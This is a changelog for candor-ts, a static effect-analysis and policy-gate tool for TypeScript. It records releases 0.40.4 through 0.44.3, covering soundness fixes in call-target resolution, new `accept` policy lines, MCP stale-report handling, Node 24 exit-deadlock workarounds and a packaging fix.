# Changelog

All notable changes to candor-ts are recorded here. Format loosely follows
[Keep a Changelog](https://keepachangelog.com/) and the family convention (candor-rust's
CHANGELOG): candor is pre-1.0 and the version tracks the spec: X.Y is the spec rung, and a **patch (X.Y.Z)
adds no rung but can and routinely does change gate verdicts** — read every ⚠ entry before bumping
a pin. Behavioural changes are always in the
soundness-increasing direction (the §4 trust contract) — and a **⚠** marks an entry that affects
report bytes or gate verdicts (regenerate baselines / expect verdict changes across it).

## Unreleased

## [0.44.3] — 2026-12-01

- Version alignment with the 0.44.3 family patch (candor-rust's disclosure-only hedge lanes). No behaviour change in candor-ts.


## [0.44.2] — 2026-11-30

- Version alignment with the 0.44.2 family patch (the rust R2121 consumer-hedge fix and the swift R2094 floor-hedge fix). No behaviour change in candor-ts.


## [0.44.1] — 2026-11-28

- Version alignment with the 0.44.1 family patch (the rust and swift floor lanes and the swift no-execution fix). No behaviour change in candor-ts.

## [0.44.0] — 2026-11-28

- **Declares spec ⟨0.44⟩.** The SPEC §4 `dispatchesOn` clarification matches what candor-ts already does; no behaviour change. Docs and `package.json` name 0.44.

- CI: `ci.yml` also runs on pushes to `lane/**` branches, so a lane's branch is gated by CI before it is joined.

## [0.43.0] — 2026-11-19

- **Declares spec ⟨0.43⟩.** The new SPEC §2 union clause matches what candor-ts already does (R696); no behaviour change. Docs and `package.json` name 0.43.

## [0.42.1] — 2026-11-13

- **0.42.0 on npm did not start: `env.mjs` was not in the package.** The ⟨0.42⟩ result-moving-switch module is imported by
  `scan.mjs`, `query.mjs`, `gate-core.mjs` and eight more, but `package.json` `files` did not list it, so
  `npx candor-ts@0.42.0` died with `ERR_MODULE_NOT_FOUND`. Every test ran from the git tree, where the file exists.
  `files` now lists it, and a new `test-pack.mjs` (first in `npm test`) reads the list `npm pack` would publish and
  fails when a shipped module imports a file the tarball leaves out; it is calibrated by removing a file and
  requiring a finding. Verified by packing, installing and scanning from the tarball. Use 0.42.1, not 0.42.0. The self-gate excludes
  `test-pack.mjs` like the other harnesses (it spawns `npm pack`, and is not shipped).

## [0.42.0] — 2026-11-12

- **⚠ Result-moving switches are named, and a gate under one refuses (SPEC ⟨0.42⟩ §2 `switches`, §3.4, §3.3 cause (e); SOUNDNESS R1634).**
  `CANDOR_CT2_OFF`, `CANDOR_CT_ORACLE_OFF` and `CANDOR_CT_SITE_FALLBACK=A|B` silently changed what a scan reported while the report
  still said `"spec": "0.41"`. The report now carries `switches` (names, sorted, omitted when empty); `scan --policy`,
  `gate --report`, the MCP `candor_gate` tool and the advisory verbs `unverified`, `fix-gate` and `whatif` refuse with exit 2 and the
  §3.1 refusal document naming them, when the process consulted a switch or the report carries `switches`; a refused `scan --policy
  --out` still writes its report; a chained dependency report carrying `switches` adds a stderr advisory and the verdict key
  `switchedDependencies`. With no switch set, output is byte-identical. Every environment read now goes through `env.mjs`
  (`envSwitch`/`envTrace`/`envOperator`/`childEnv`), and `test-env-lint.mjs` fails the suite on any other (seeded, AST-based).


- **⚠ A scope token that occurs only INSIDE a unit's parenthesised disambiguator no longer binds that unit (SPEC §6.2 ⟨0.42⟩,
  SOUNDNESS R1549, R1550's matcher half).** A co-path unit's `fn` ends in a disambiguator whose content carries the path
  separators (`bank.Bank.pay(ua.user.User)`, `m::S::act(tm::Tr)`). `scopeMatches` and `scopeMatchesPermitted` split the whole
  name on `.`/`:`, so `deny Fs user`, `deny Fs User` or `deny Fs Tr` fired on a function that merely TAKES that type (a
  fabricated violation), and `only app -> user` was satisfied by such a callee. Both now segment with `nameSegments`, which splits
  only outside the disambiguator (and an optional `#N`) and keeps it attached to the last segment, a scope being segmented by the
  same rule. Direction: every change makes a matcher NARROWER. A deny/pure/allow/forbid/`only`-from scope that names a real path
  segment binds exactly as before; the bare path still binds by last-segment prefix and the full disambiguated scope binds
  exactly. `only <from> -> <to>`'s permitted side is an exact-segment match, so `only x -> bank.Bank.pay` no longer permits
  `bank.Bank.pay(ua.user.User)` (fail-closed; name the member, or its owner). candor-ts publishes no such names itself, so a
  scan of TypeScript source is byte-for-byte unchanged; the verdicts that move are `gate --report` / CANDOR_DEPS over another
  engine's co-path report. Pinned by conformance PART 107 (`h_tok_mid`, `h_tok_last`, `h_tok_rs` now pass; their xfails retire).

- **A red violation on a unit keyed by POSITION that no `accept` line can cover now says why, on stderr, from both the gate and
  `candor-ts-query accepts` (the port of candor-java's ⟨0.41.3⟩ text).** A closure keyed `name#<line>:<col>` that no function
  row calls (it is returned, or stored in a variable, field or collection, rather than called where it is made) is covered by no
  entry: the report carries no row whose effects include it. The gate and `accepts` now say so, give the remedies that work
  (move its body into a NAMED function and accept that, or call it where it is created) and that accepting a function it
  calls does not cover it. Where the closure IS called by a function row, `accepts` replaces "give it a NAME" with the exact
  line to accept for that function, or, when that function has no violation row of its own under the rule, the extract
  remedy. The creating function is named only when a function row calls the closure; otherwise the text says the run does not
  record it, because the report carries no extent that would let the engine say which function lexically contains an
  uncalled closure. Text only: no verdict, exit code, stdout, report byte, `--gate-json` document or `accepts` plan
  (text or `--json`) changes, checked byte for byte over scan, `gate --report` and `accepts` runs of fixtures that hit each path.
  A policy with no `accept` line prints nothing new.

- **No more `process.exit()` after analysis in `policy.mjs`, `verify.mjs` and `watch.mjs` (Node 24 shutdown deadlock,
  nodejs/node#64274; the same fix 0.41.2 made for `scan.mjs`, `query.mjs`, `mcp.mjs` and `lsp.mjs`).** `policy.mjs`'s
  unreadable-`.candor/config` refusal (exit 2) is reached after analysis, when `scan --policy` resolves the policy's
  config vocabulary and when a `query` verb reads it; it now throws a `PolicyExit` (a `QueryExit` inside `query`) that
  the entry file records as `process.exitCode`. `candor-ts-verify` ends every verdict (0/1/2, `--json`, syscall mode)
  through a thrown `VerifyExit`, and `candor-ts-watch`'s SIGINT/SIGTERM stop clears its timer and exits 0 naturally.
  Left alone, on purpose: usage errors in `watch.mjs` (before the first scan), the engine-pin and config-load refusals
  in `scan.mjs` (before analysis), the MCP/LSP servers' use of the policy refusal (they only read reports, their request
  handlers would turn a thrown error into a reply, so they keep `process.exit`), and the repo's own harness scripts
  (`fuzz`, `check`, `sensitivity`, ... run scans as child processes). Stdout, stderr, exit codes and the
  `--gate-json` / report files are byte-identical on 27 fixture runs (exit 0/1/2, `--json`, a 1.09 MB `gate --json`
  through a pipe). The unit test now covers `policy`, `verify`, `watch`, `accepts`, `gate-core` and `contract` as
  well, and fails on a seeded `process.exit` in each.

## [0.41.3] — 2026-11-06

- **No change to candor-ts.** The version moves with the 0.41.3 family patch (a candor-java fix).


## [0.41.2] — 2026-11-05

- **A scan no longer hangs at exit on Node 24.** `scan.mjs` ended a gate verdict (a violation, exit 1; a refusal or
  an incomplete verdict, exit 2; `--json`) with `process.exit()`, which on Node 24 can deadlock in platform
  shutdown: a V8 background worker parked waiting for a GC that the joining main thread never runs
  (nodejs/node#64274, open upstream). The report and verdict were already written; the process never exited.
  candor-spec CI on ubuntu-26.04 (Node 24.22.2) hung this way in conformance PARTs 38, 98 and 104 across six runs
  since 2026-11-02. Every module-level exit is now `process.exitCode` plus a fall-through to the end of the file,
  which disposes the isolate before the platform and does not hang; the crash handler exits the same way. The only
  `process.exit` calls left run before any analysis (engine pin, config load), and a unit test pins that.
  Reproduced on macOS with Node 24.13 under `--stress-concurrent-allocation`: 15 of 67 runs hung before, 0 of 67
  after. Report bytes, stdout, stderr and exit codes are unchanged on 90 fixture runs (exit 0/1/2, with and
  without `--json`).
- **`candor-ts-query` and the MCP and LSP servers no longer exit through `process.exit()` either.** Every query
  verb exit is a thrown `QueryExit` that one handler turns into `process.exitCode`, so the process ends naturally;
  every `catch` in `query.mjs` rethrows it first, so no handler can swallow an exit. The servers end on stdin EOF
  (and LSP `exit`) by closing stdin and draining, with a 2 s unref'd `process.exit` fallback only if some other
  handle keeps them alive (measured: they exit in 0.04–0.08 s). The unit test now covers all four entry files and
  fails on each old one. Over 91 query invocations (every verb, exit 0/1/2, with and without `--json`), exit code,
  stdout, stderr and `--gate-json` files are identical except one: ⚠ **`gate --json` over a large report through
  a pipe was truncated at 65,536 bytes (invalid JSON); it is now the whole 1.59 MB document.** `console.log` is
  asynchronous on a pipe and `process.exit()` discarded the rest; a natural exit flushes it.
- **The `--workspace` and `--dep-inits` dependency re-scans have a deadline (600 s).** They had none, so one child
  that never returned hung the whole scan. On expiry the child is killed, stderr names the dependency, and it is
  handled as a dependency that failed to scan: not chained, so its calls read Unknown/invisible.

## [0.41.1] — 2026-11-04

- `candor-ts-query accepts` (and MCP `candor_accepts`) with no report: still refuses (the current scan, not the baseline, is what the CI gate judges), but now names the config's `baseline` it did not use and why, and prints the two commands that work (`candor-ts . --out .candor/report`, then `candor-ts-query accepts --report .candor/report …`). The policy already came from `.candor/config`.
- `candor-ts-query accepts`: every violation the proposal leaves red now carries its reason and remedy on stderr, grouped by reason (positional key, `(hash, fn)` twin, unwritable name, `Unknown` with no reason class, ambiguous entry). The JSON plan is unchanged.

## [0.41.0] — 2026-11-03

- **MCP `candor_accepts` (SPEC §6.2 ⟨0.41⟩).** An agent using candor through MCP can now ask for the proposed policy that refreshes (or, with
  `adopt:true`, adopts) `accept` lines. It runs this engine's own `accepts --json` and returns its plan (`text`, `removed`, `narrowed`,
  `proposals`, `unnamed`, `after`, `written:false`); it writes no file. `adopt` requires an explicit `because`, which is echoed back as
  `adoptedBecause` with a notice that the caller supplied it; the tool description tells the agent never to invent one. A stale report carries
  the STALE REPORT header like every other tool, and an incomplete or refused gate is a tool error with no proposal.

- **`accepts` proposes nothing for an `exceeded` entry whose `Unknown` row carries no reason class (SPEC §6.2 ⟨0.41⟩, PART 106 q33).**
  It used to write the comment `exceeded (adds )` and the replacement line `Unknown[]`, which the gate does not honour (a
  second red run). The line is kept as it is and stderr says the row's classes are not carried.

- **`accepts` — refresh or adopt `accept` lines as a PROPOSED policy (SPEC §6.2 ⟨0.41⟩, PART 106; port of the candor-java
  reference).** `candor-ts-query accepts [--report <locator>] [--policy <file>] [--json] [--adopt --because <reason>]`
  prints the policy with stale `accept` lines deleted, over-wide accepted entries narrowed to the rows they accepted, an
  `exceeded` entry left as written with a `# candor-accepts: exceeded (adds …) — REPLACE the line above with: …` comment,
  and, only under `--adopt --because`, one appended line per violation no entry names, carrying YOUR reason. It writes no
  file (stdout, or the plan with `--json`; the summary goes to stderr) and can only accept less: every fact comes from this
  engine's own gate, which is now `gateCore` in `query.mjs` — `gate --report` and `accepts` run the same function over the
  same bytes, and the proposal is gated again to report `after`. An incomplete analysis, a refusal or a policy with no
  rules is exit 2 with no proposal (the no-rules message names the shell-redirect trap). `--strict`, any other flag, and
  `accept` written as a verb are exit-2 usage errors; the last names `accepts`. No existing verb's output changes (the
  gate body moved verbatim; byte-identity checked over every policy fixture and verb). The CLI verb is the only route:
  the MCP server has no `candor_accepts` tool.

- **`accept` follow-ups (SPEC §6.2 ⟨0.41⟩, PART 105 r33/r34/r34b).** `accepted` is carried on an exit-1 verdict that is also incomplete (only an exit-2 document omits it), on both `scan --policy` and `gate --report`. `unverified` (CLI and MCP) over an accepted violation carries `accepted: [fn…]` and omits `ok` instead of asserting `ok: false`. `fix-gate` carries a stale entry as `staleAccepts`, `ok: false`, and `--strict` exits 1.

- **`accept` lines for KNOWN policy violations (SPEC §6.2 ⟨0.41⟩, port of the candor-java reference; the declared
  `spec` stays ⟨0.40⟩ until the family floor moves).** `accept <fn> <Effect>… for <rule tokens> because <reason>` takes
  ONE named row out of `violations` and lists it in a new `accepted` verdict key (statuses `accepted`, `exceeded`,
  `ambiguous`, `unjudged`). A row is accepted only when the entry names the producing rule LINE (by its raw tokens), the
  unit's exact `fn` (no prefix, no suffix folding), and covers every effect of the row (an `Unknown` only under an
  explicit `Unknown[class,…]` containing every class of the row's `reasonClass`). Anything this engine cannot read
  exactly stays red: a malformed line is ignored and listed in `ignored`; a positional key (a function-scoped unit
  `f#<line>:<col>`, an anchor-path ordinal, a nameless unit's `<callable>@…` tag) is refused — accept the enclosing
  function instead, and its entry also covers the nested units it lists in `calls`, but only when the same entry accepts
  the enclosing row in the same run and the nested unit's effects are a subset; two units sharing a name under different
  hashes are accepted by neither; `allow` and `only` lines cannot be accepted; a typo'd effect or class on an accept line
  is the exit-2 policy error. A STALE entry is a new violation, `AS-EFF-012` (exit 1), whose message names the policy
  line and says to delete it. The human channel prints `N violation(s) accepted by policy; M new` on every run that
  accepted anything. An all-accepted run beside an unevaluated rule or an incomplete analysis exits 2, and the exit-2
  incomplete document drops `violations` and `accepted` only when the policy carries `accept` entries. Every route that
  evaluates a policy applies it: `scan --policy`, `gate --report` (byte-equal `accepted`), the MCP `candor_gate` tool,
  and the LSP diagnostics (an accepted unit is not squiggled); `unverified` and `candor_unverified` no longer call a
  layer clean while an accepted violation is in it. Without `accept` lines every verdict, report and exit code is
  byte-identical (630 cells: 21 policies × 2 targets × the scan route, both `gate --report` forms, `parsepolicy`,
  `fix-gate`, `unverified`, `whatif` and `fix`). Pinned by conformance PART 105.

- **MCP: a report older than the source it describes no longer answers as current (MCP-STALE-REPORT).** `candor_*`
  tools answered from whatever report was on disk, so after an edit `candor_gate` could still say `ok:true` about code
  that no longer existed. A report records unit NAMES (`analyzed.digest`), not the bytes it read, so freshness is by
  time: a source file (ts/js/rs/swift/java/kt/scala/groovy, outside node_modules/build output) modified after the
  OLDEST report file for the prefix makes the answer STALE. A stale answer gets a leading plain-text
  `candor: STALE REPORT …` content item and a `stale` key (array results wrap as `{result, stale}`), and a stale
  `ok:true` is WITHDRAWN (`ok` absent, the existing "cannot evaluate" convention). `resources/read` tags the item
  `_meta.candorStale`. Limits: an edit made while the scan was still running, or a tool that restores old mtimes, is not
  seen; a `touch` or branch switch reads stale (safe direction). `CANDOR_MCP_FRESHNESS=off` disables it. This server
  also fronts `candor mcp` for java/rust/swift reports (no other engine ships an MCP server).

## [0.40.18] — 2026-10-31

- **⚠ The implicit sites come from an EXECUTED site table (call-target round 2; SOUNDNESS R1248, R1435, R1434).** Which
  syntax forms and builtin call positions make the platform run a member the program may supply was ~20 hand lists
  in the coercion, iteration, `using` and copy readers (operator sets, `String`/`JSON.stringify`/`Object.assign`/
  `Object.entries`/`values`/`structuredClone`/`Reflect.get`/`set`/`Array.from` by TEXT, the array `join`/`toString`/
  `toLocaleString` list, `OBJECT_PROTO_HOOKS`); a site no list named produced no edge and no `Unknown`. They are
  deleted. One table, embedded in `scan.mjs` and generated by `calltarget/sitetable/oracle.cjs` — which executes every
  syntax form and every argument / receiver-element position of every ECMA-262 builtin under node with a probe whose
  hooks record that they ran — now names each site and its hooks, keyed by SyntaxKind or by the DECLARATION the call
  resolves to (`ObjectConstructor.assign`, `StringConstructor.(call)`, `Array.sort`), never by callee text. Newly
  CHARGED where the hook body is an analysed unit (gate `deny <E>` 0 → 1 on the caller): `x == y` / `!=`, `Number(x)`,
  `Math.*`, `parseInt`, `isNaN`, `new Date(x)`, `o[x]` and `x in o` keys, `++`/`--`, the bitwise compound assignments,
  nested `JSON.stringify({ a: x })` / `[x]`, `await x` and an async `return x` of a thenable, `Promise.resolve`/`all`/
  `race`/`any`/`allSettled`, `new Set(x)` / `Map` / `WeakMap` / `WeakSet`, `Object.fromEntries`, `yield* x`,
  `[a] = x`, `arr.sort()` / `toSorted()` over elements, `x instanceof C` (C's static `[Symbol.hasInstance]`),
  `s.split(r)` / `replace` / `match` / `search` (the `[Symbol.*]` protocol), `structuredClone({ a: x })`. Shadowing is
  answered by the declaration: a project's own `const Object = { assign() {} }` is no longer a copy site.
  `node calltarget/sitetable/oracle.cjs --check scan.mjs` re-executes the table and fails on any difference; the
  embed refuses unless every 0.40.17 hand entry is reproduced (74/74; one hook DIFFERENCE accepted and recorded:
  `arr.toLocaleString()` runs the elements' `toLocaleString`, not `valueOf`). Not in the table, by name: the logging
  sinks (host/library code), a builtin body's reads of `this`/argument properties (`Error.prototype.toString` →
  `message`, `@@species`, a `Map` subclass's `set` run by its constructor), and callbacks handed to a builtin.
- **⚠ The copy, `Reflect.get`/`set` and destructuring accessor readers ask the target oracle (R1435).** `{ ...x }`,
  `const { ...r } = x`, `Object.assign(t, x)`, `Object.entries`/`values(x)`, `JSON.stringify(x)` and `structuredClone(x)`
  over an interface-, type-literal- or generic-typed source now reach the IMPLEMENTORS' own (object-literal) getters,
  and `const { k } = x` / `Reflect.get(x, "k")` reach every implementor getter a lookup can run. A copy still never
  runs a class-body getter (prototype, non-enumerable — R115), and a value that is EXACTLY `new C()` (directly or
  through a `const`) is answered from C alone, without the override / conformer descent. An object-literal getter has
  no minted unit, so these sites DISCLOSE (`Unknown[reflect:accessor:…]`) rather than charge.
- **⚠ R246's `any` parameter no longer reads the caller's value after a reassignment that dominates the use (R1434).**
  `function f(x: any) { x = clone(x); return x.k; }` was charged the caller's value type's getter; it now falls to the
  `any`-receiver residue (`Unknown[reflect:accessor:any-receiver]` where a project accessor of that name has effects).
  The check is dominance, not "assigned anywhere": a read before the assignment, or in a loop body the assignment
  follows, keeps the caller's value (the round-1 typed-parameter rule moves to the same test).
- **⚠ A CommonJS `require` binding is an import, not an escape (J3).** `const { f } = require("./m")` and
  `const f = require("./m").f` were read by parameter provenance as handing `f` to unseen code, so a JS function
  imported that way lost its callers' argument types and an untyped `${x}` / `x.k` / `for…of x` inside it read SILENT
  (`deny <E>` exit 0 over an executed effect). They now bind like `import { f }`, provided every use of the local is a
  call; a binding the importer passes on (`xs.forEach(f)`) still escapes. Matrix (JS split-module arm): caller SILENT
  2,379 → 2,337, 36 DISCLOSED → CHARGED, 0 toward silence, 0 new FABRICATED, controls 10 OVERDISC → CLEAN and 8 CLEAN
  → OVERDISC. Corpus A/B: no change (the TypeScript roster is scanned without `--allow-js`, so no row reaches it).
  Fabrication control on real CommonJS (`--allow-js`, eslint, npm, mocha, eslint-plugin-react, knex, express, vs the
  round-2 build): 0 rows added, 0 concrete effects gained or lost, 2 new call edges (npm `jsonError` → `Npm.get loaded`,
  genuine; knex `wrap` → `Builder.toString`, a real `value + ''` site on a branch an object never reaches — no effect).
  A caller passing a declared `Object` (JSDoc `{Object}`) no longer silences the `any`-receiver hedge it found removed.
- **⚠ A constructor value runs static members, not the subclasses' instance accessors.** `this.k` / `const { k } = this`
  in a static method (or any `typeof C` value) was answered with every subclass's INSTANCE accessor `k` — on published
  0.40.17 a static method reading `this.description` was charged the effects of the instance getter `get description`,
  which never runs there (`deny <E>` 1 → 0 on such methods; executed fixture). Found by the CommonJS A/B on npm's
  `BaseCommand.getUsage`; one npm row (`StagePublish.<static-init>`) loses an `Unknown` it carried only through that edge.
- The object-spread opaque-value hedge reads `callback:opaque-copy:*` (it read an iteration's
  `callback:opaque-iterable:*`); the class (`callback:` → `indirect`) is unchanged.
- `CANDOR_CT2_OFF=1` is the round-2 measurement switch (the table restricted to its 0.40.17 rows, the copy readers
  without the oracle, the round-1 reassignment rule): on the call-target matrix it reproduces published 0.40.17
  unit-for-unit. `CANDOR_CT_SITE_FALLBACK=A|B` (OFF by default, not shipped) is the proposed site clause's disclosure
  fallback, for pricing only.
- Measured, in gate terms. Call-target matrix (8,762 executed cells, caller units, vs published 0.40.17): `deny <E>` /
  `deny <E> Unknown` SILENT 3,433 → 2,379, FABRICATED 9 → 7, no unit toward silence, pure/sibling controls move only
  CLEAN → OVERDISC (512 — 258 `await` over a pure thenable whose `then` calls its callback parameter, 222 `==` /
  `Number()` / nested JSON over a dependency interface — the R613 shape, the rest unminted object-literal getters).
  Corpus A/B vs npm 0.40.17 (28 entries + 8 chained): 0 rows gain a concrete effect, 0 lose one, 0 lose `Unknown`;
  6 rows newly `Unknown` (the existing opaque-iterable hedge at newly recognised `new Set(x)` sites, and copy
  disclosures), 0.011% of 56,365 analysed units; 0 `deny` gate flips 1 → 0.

## [0.40.17] — 2026-10-25

- **⚠ One target oracle for the implicit readers (call-target round 1; SOUNDNESS R1408, R1311).** "Which bodies can
  run when member M is invoked on this value?" had a separate answer in the coercion, accessor, iteration, `using`
  and member-reference readers, each with a different subset. They now ask one function, `bodiesFor`: the declared
  member and every override in the receiver's subtree, every visible implementor of an interface arm (and its
  subclasses), every local subclass of a class arm, a type parameter through its constraint, and the value types
  the visible call sites pass — for a TYPED parameter too, not only an `any` one. Newly charged, all executed in the
  call-target matrix: a getter read through an interface / type literal / generic / field receiver (T2); `for…of`
  and spread over an interface, generic, field, structural or base-class iterable (T3); a member REFERENCE through a
  base or abstract class — `setTimeout(b.m)`, `xs.forEach(b.m)`, `.then(b.m)`, `b.m.call(b)` (T1); `${x}`,
  `String(x)`, `+x`, `"" + x` over `T extends I` (R1311 `c_gentostr`); and an explicit `x.toString()` /
  `valueOf()` / `toLocaleString()` through an abstraction that does not declare it (R1311 `c_expl`, T4). The
  minted-unit rule: a body the oracle names but this scan minted no unit for is DISCLOSED
  (`Unknown[dispatch:…]`), never counted as resolved. Retired: `coercionChaClasses`, `localClassMember`,
  `accessorOverrideFanOut`, the accessor reader's two private value-type walks, and the iteration / `using` readers'
  own-declaration lookups. `CANDOR_CT_ORACLE_OFF=1` is the measurement switch. The matrix is now in the repo
  (`calltarget/run.sh`). Three over-charges removed on the way, each found by an independent edge checker over
  the corpus A/B: a plain `const x = …` was read as `await using` (`NodeFlags.AwaitUsing` is `Const | Using`, and
  the flag was masked, not compared) and edged to `[Symbol.asyncDispose]` — on typeorm this charged `Rand` to
  `MysqlDriver.connect`, `AuroraMysqlDriver.connect` and `SapDriver.connect`, which no longer carry it; object
  spread `{ ...x }` no longer asks for an iteration target; and a typed parameter's call-site value is not used
  where the body reassigns the parameter or the use site's narrowed type excludes it.

## [0.40.16] — 2026-10-24

- **0.40.16 family patch: no change to candor-ts.** Version aligned with the family line. Open against this engine, recorded in candor-spec SOUNDNESS: the PART 102 consumer duty (R1356, R1365), the reasonless foreign union (R1358) and the 12-implementor over-hedge (R1369, NOTSILENT).

## [0.40.15] — 2026-10-22

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.14.** Only the
  engine's version string moves. The family fixes in this cut: candor-java brings back R1235 with the R1239 union-reason chain and fixes R1337 (a cause-message constructor no longer charges every project `getMessage`); candor-rust closes the R1265/R1319 dispatch silences, R1347 (a projection receiver, an aliased local trait, a std-supertrait member) and hedges R1324 (a union entry whose contributor dispatches further).

## [0.40.14] — 2026-10-21

- **⚠ A UTF-8 BOM at byte 0 of a policy file is now stripped before the policy is read (R1224, ruled
  2026-10-20, four-way).** Before, the first rule of a BOM'd policy was dropped as an "unknown rule kind":
  a one-rule policy refused at exit 2 and a multi-rule one silently lost its first rule (exit 0 where that
  rule fires). Now that rule is evaluated. Only ONE BOM, only at offset 0: a BOM at the start of a later line,
  or a second one right after the first, is still a token character and its line is still ignored. Every
  policy route reads through `parsePolicy` (scan `--policy`, the peek, `gate`, `whatif`, `fix`, `fix-gate`,
  `unverified`, MCP, LSP), so all of them change together. `.candor/config` and report JSON are unchanged
  (R1250 is separate).
- **⚠ A coercion operand behind `as any` (or `as unknown as T`, `<any>x`, or an `any` parameter whose every
  call site is visible) now reaches the value's real coercion hooks (R1248, the `as any` half).**
  `(x as any) + 1`, `(a as any) < b`, `-(x as any)`, `` `${x as any}` ``, `String(x as any)` and
  `JSON.stringify(x as any)` ran `V.valueOf`/`toString`/`toJSON`, but the caller was ABSENT and `deny Fs`
  exited 0, because the operand was typed at the cast (`any`) and `any` declares no members. The value type
  now comes from the same helper the accessor arm already used (R246/R780). Executed fixture: 12 of 12 subjects
  went from ABSENT to charged, `deny Fs <fn>` went 0→1 on each, and 4 executed-pure controls (a primitive
  behind the cast, a class with no local hook, and its `JSON.stringify`) stayed pure. No new coercion SITES
  were added.
- The comment above `coercionTargets` no longer claims an inherited `Object.prototype.toString` "provably
  does nothing". It now names the two silent exceptions, `Error.prototype.toString` (reads `name`/`message`)
  and `@@toStringTag`, and points at R1248. Comment only.

## [0.40.13] — 2026-10-19

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.12.** The source is
  identical to the v0.40.12 tag (`01b8e21`); only `package.json` and the shrinkwrap's root `version` move.
  The family fixes in this cut: candor-rust closes silent under-reports in candor-scan where a trait in scope beats
  the inherent method a call resolved to (R1202, R1206), on local and reference receivers and overriding blanket impls
  (R1207–R1209), and three `cargo candor` baseline holes that let `guard` pass a real regression (R1213–R1215);
  candor-java decides `equals`/`hashCode`/`toString`/`compareTo` on an `Object` from its producers, so effectful
  overrides past the twelve-override bound, string concatenation and `Map.entry(...).hashCode()` are charged (R1201,
  R1203–R1205, R1217).

## [0.40.12] — 2026-10-16

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.11.** The source is
  identical to the v0.40.11 tag (`edfd7a1`); only `package.json` and the shrinkwrap's root `version` move.
  candor-rust closes silent under-reports in candor-scan: a macro-made operator impl no longer takes the call edge
  from a hand-written one (R1180, so bigdecimal's operator code gets its real edges back), a macro-made
  compound-assignment impl gets a unit (R1182), and a value handed to a chained dependency's bit-operator or
  conversion body is disclosed (R1181, R1186, R1196, R1197). candor-java charges a comparator where a sorted
  container or a sort runs it and follows more ordering shapes (R1184, R1188, R1189, R1195, R1198), and discloses as
  `Unknown` a framework member its generated table cannot vouch for (R1193). candor-swift is a version-only cut too.
  candor-spec carries the register only (`SPEC.md` and `conformance/` are unchanged since 0.40.11).


## [0.40.11] — 2026-10-15

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.10.** The source is
  identical to the v0.40.10 tag (`903ce21`); only `package.json` and the shrinkwrap's root `version` move.
  candor-rust closes two silent under-reports in candor-scan (a compound assignment `a += b` on an effectful
  `AddAssign`-family impl, R1177; a trait default inherited by one of two same-named implementors, R1171). candor-java
  charges the elements' `compareTo` when a collection of project values is sorted or ordered (R1179) and discloses a
  collection handed to a chained dependency (R1174). candor-swift makes its report the same on every run (a 0.40.10
  report could differ between identical runs on some projects, R1175) and reaches the `==`/`hash`/`isEqual` witnesses
  a comparison runs in more shapes (R1175, R1176, R1185). candor-spec carries the register only (`SPEC.md` and
  `conformance/` are unchanged since 0.40.10).


## [0.40.10] — 2026-10-14

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.9.** The source is
  identical to the v0.40.9 tag (`3283e56`); only `package.json` and the shrinkwrap's root `version` move.
  candor-rust carries candor-scan fixes that close silent under-reports (a dependency's operator impl on a
  primitive; in-crate generics that run a std-trait method, iterate or compare their argument; `.await` on a
  crate-local future; `impl Tr for dep::X` beside a local `X`; R1164, R1167–R1169), a disclosure for a local
  std-trait impl handed to a chained dependency (R1165), and deep-engine drops inside std and generic bodies
  (R1117). candor-java models the JDK's collection operations for `equals`/`hashCode` re-entry and removes the false
  `List.add` charge (R1166). candor-swift discloses a user `Equatable`/`Comparable`/`Hashable` witness handed to a
  chained package (R974 (a)). candor-spec carries the register only (`SPEC.md` and `conformance/` are unchanged
  since 0.40.9).


## [0.40.9] — 2026-10-13

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.8.** The source
  is identical to the v0.40.8 tag (`4175a1b`); only `package.json` and the shrinkwrap's root `version` move.
  candor-rust carries scan-only fixes that close silent under-reports (operators reached through a cast,
  a reference-to-primitive impl or a macro-made impl; glob-imported types; a bin calling its own library;
  `macro_rules!` names defined twice; `pub` trait default bodies; R1150–R1157, R1159–R1162) and drops the
  `Rand` charge on `getrandom::Error`'s methods, and candor-spec carries the register only (`SPEC.md` and
  `conformance/` are unchanged since 0.40.8).


## [0.40.8] — 2026-10-13

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.7.** The source
  is identical to the v0.40.7 tag (`d54655f`); only `package.json` and the shrinkwrap's root `version` move.
  candor-rust carries scan-only operator, comparison, macro-expansion and parameter-typing fixes (R1130,
  R1131, R1136, R1137, R1139–R1146, R1149), and candor-spec carries the register only (`SPEC.md` and
  `conformance/` are unchanged since 0.40.7).

## [0.40.7] — 2026-10-12

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.6.** The
  source is identical to the v0.40.6 tag (`f4aa401`); only `package.json` and the shrinkwrap's root
  `version` move. candor-rust carries the scan-only drop-glue and comparison fixes (R198, R200/R1121, R201,
  R209, R323, R1111, R1120, R1122–R1125, R1127, R1129, R1134 and R1128's derive route), and candor-spec
  carries the register only (`SPEC.md` is unchanged since 0.40.6).


## [0.40.6] — 2026-10-11

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.5.**
  The source is identical to the v0.40.5 tag (`3ca4b9a`); only `package.json` and the shrinkwrap's
  root `version` move. candor-rust carries R1098 and the drop-glue per-row fixes, candor-swift R1109,
  and candor-spec a SPEC §3.1/§6.2 clarification (a class filter is answered as written; a
  present-and-empty `netClass` is read as absent) that codifies how every engine, this one included,
  already answered.


## [0.40.5] — 2026-10-11

- **Version-only cut to keep the family on one build line — no change to candor-ts since 0.40.4.**
  The source is identical to the v0.40.4 tag (`79819c1`); only `package.json` and the shrinkwrap's
  root `version` move. candor-java and candor-swift carry the 0.40.5 fixes, and candor-spec a
  clarification of SPEC §6.2 that codifies how every engine, this one included, already matched an
  `only` rule's scopes.

## [0.40.4] — 2026-10-10

- ⚠ **A stored `process.env` is followed through a function's RETURN, DESTRUCTURING, a PROMISE, and a constructor
  PARAMETER PROPERTY** (SOUNDNESS R935). `const v = getEnv(); f() { return v.SECRET }`, the result put in an array,
  object literal, class field or `any[]`, `ident(process.env)`, an `async` callee, `Promise.resolve(process.env)`,
  `const { env: e } = cfg`, `const [e] = [process.env]` and `class B { constructor(public v) {} }` each left the reader
  ABSENT (executed). They are now `Env`; a call's returned parameter is read as THAT site's argument, so `ident({})`
  is not the environment. A slot on the global object and an `any` member a type declares now disclose
  `Unknown[env-maybe-read]`. A parameter property is MUST only when every `new` site passes the environment.
